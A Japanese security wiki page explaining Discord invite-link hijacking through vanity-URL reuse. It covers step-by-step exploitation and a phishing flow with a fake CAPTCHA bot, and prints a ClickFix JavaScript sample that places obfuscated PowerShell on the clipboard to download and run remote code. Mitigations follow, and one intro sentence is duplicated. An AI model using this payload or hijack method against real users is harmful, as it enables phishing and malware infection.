# <span class="translation-source-anchor" id="discord-invite-hijacking"></span>Discord招待リンクの乗っ取り

{{#include ../../banners/hacktricks-training.md}}

Discord招待リンクの乗っ取りは、カスタムバニティリンクの再利用ルールを悪用します。有効期限が切れた一時招待コード、または削除された、英小文字と数字のみで構成される恒久コードは、レベル3ブースト済みサーバーのバニティリンクとして登録できる場合があります。元のサーバーがレベル3ブーストを失った場合も、カスタムバニティリンクが利用可能になります。大文字を含む一時招待の場合、通常の招待リンクが有効な間に、攻撃者が小文字のバニティ形式を先に登録できます。ただし、リダイレクトが始まるのはその招待リンクの有効期限が切れた後です。ただし、リダイレクトが始まるのはその招待リンクの有効期限が切れた後です。<sup>[[1]](#references)[[2]](#references)</sup>

## <span class="translation-source-anchor" id="invite-types-and-hijack-risk"></span>招待リンクの種類と乗っ取りリスク

確認されているリスクは招待リンクの種類によって異なります。<sup>[[1]](#references)[[2]](#references)</sup>

| 招待リンクの種類           | 乗っ取り可能か | 条件／コメント                                                                                       |
|-----------------------|-------------|------------------------------------------------------------------------------------------------------------|
| 一時招待リンク | ✅          | 有効期限が切れるとコードが利用可能になり、ブースト済みサーバーがバニティURLとして再登録できます。 |
| 恒久招待リンク | ⚠️          | 削除され、英小文字と数字のみで構成されている場合、コードが再び利用可能になることがあります。        |
| カスタムバニティリンク    | ✅          | 元のサーバーがレベル3ブーストを失うと、そのバニティ招待リンクが新規登録可能になります。    |

## <span class="translation-source-anchor" id="exploitation-steps"></span>悪用手順

1. 偵察
   - 公開情報源（フォーラム、ソーシャルメディア、Telegramチャンネル）を監視し、`discord.gg/{code}`または`discord.com/invite/{code}`の形式に一致する招待リンクを探します。<sup>[[1]](#references)</sup>
   - 対象となる招待コード（一時またはバニティ）を収集します。<sup>[[1]](#references)</sup>
2. 事前登録
   - レベル3ブースト権限を持つ既存のDiscordサーバーを使用するか、新たに作成します。<sup>[[1]](#references)[[2]](#references)</sup>
   - **サーバー設定 → バニティURL**で、対象の招待コードを設定できるか試します。受け付けられた場合、そのコードは悪意のあるサーバーによって確保されます。<sup>[[1]](#references)</sup>
3. 乗っ取りの有効化
   - 一時招待の場合は、元の招待リンクの有効期限が切れるまで待ちます（または、発行元を管理している場合は手動で削除します）。<sup>[[1]](#references)</sup>
   - 大文字を含むコードの場合、小文字のバリエーションはすぐに取得できますが、リダイレクトが有効になるのは有効期限が切れた後です。<sup>[[1]](#references)</sup>
4. 気付かれないリダイレクト
   - 乗っ取りが有効になると、古いリンクにアクセスしたユーザーは、シームレスに攻撃者が管理するサーバーへ転送されます。<sup>[[1]](#references)</sup>

## <span class="translation-source-anchor" id="phishing-flow-via-discord-server"></span>Discordサーバーを介したフィッシングの流れ

1. サーバーのチャンネルを制限し、**#verify**チャンネルだけが表示されるようにします。<sup>[[1]](#references)</sup>
2. ボット（例：**Safeguard#0786**）を導入し、新規参加者にOAuth2での認証を促します。<sup>[[1]](#references)</sup>
3. ボットは、CAPTCHAや認証手順を装って、ユーザーをフィッシングサイト（例：`captchaguard.me`）にリダイレクトします。<sup>[[1]](#references)</sup>
4. **ClickFix**のUXトリックを実装します。<sup>[[1]](#references)</sup>
   - CAPTCHAが壊れているというメッセージを表示します。
   - **Win+R**ダイアログを開き、あらかじめ読み込まれたPowerShellコマンドを貼り付けてEnterキーを押すようユーザーを誘導します。

### <span class="translation-source-anchor" id="clickfix-clipboard-injection-example"></span>ClickFixによるクリップボード注入の例

このキャンペーンでは、JavaScriptを使って悪意のあるPowerShellコマンドをクリップボードにコピーしました。<sup>[[1]](#references)</sup>

```javascript
// Copy malicious PowerShell command to clipboard
const cmd = `powershell -NoExit -Command "$r='NJjeywEMXp3L3Fmcv02bj5ibpJWZ0NXYw9yL6MHc0RHa';` +
            `$u=($r[-1..-($r.Length)]-join '');` +
            `$url=[Text.Encoding]::UTF8.GetString([Convert]::FromBase64String($u));` +
            `iex (iwr -Uri $url)"`;
navigator.clipboard.writeText(cmd);
```

この手法は、ファイルを直接ダウンロードさせることなく、見慣れたUI要素を利用してユーザーの警戒心を下げます。<sup>[[1]](#references)</sup>

## <span class="translation-source-anchor" id="mitigations"></span>緩和策

- 恒久的な招待リンクを優先し、コードに大文字を少なくとも1文字含めるようにしてください。大文字を含む削除済みの恒久コードは、カスタムURLとして再利用できません。<sup>[[1]](#references)</sup>
- 招待コードを定期的に変更し、古いリンクを無効にします。
- Discordサーバーのブースト状況とカスタムURLの取得状況を監視します。<sup>[[1]](#references)[[2]](#references)</sup>
- サーバーが本物かどうかを確認し、クリップボードから貼り付けたコマンドを実行しないよう、ユーザーに周知します。

## <span class="translation-source-anchor" id="references"></span>参考資料

- [1] [信頼から脅威へ：乗っ取られたDiscord招待リンクを使った多段階マルウェア配信](https://research.checkpoint.com/2025/from-trust-to-threat-hijacked-discord-invites-used-for-multi-stage-malware-delivery/)
- [2] [カスタム招待リンク – Discordサポート](https://support.discord.com/hc/en-us/articles/115001542132-Custom-Invite-Link)

{{#include ../../banners/hacktricks-training.md}}
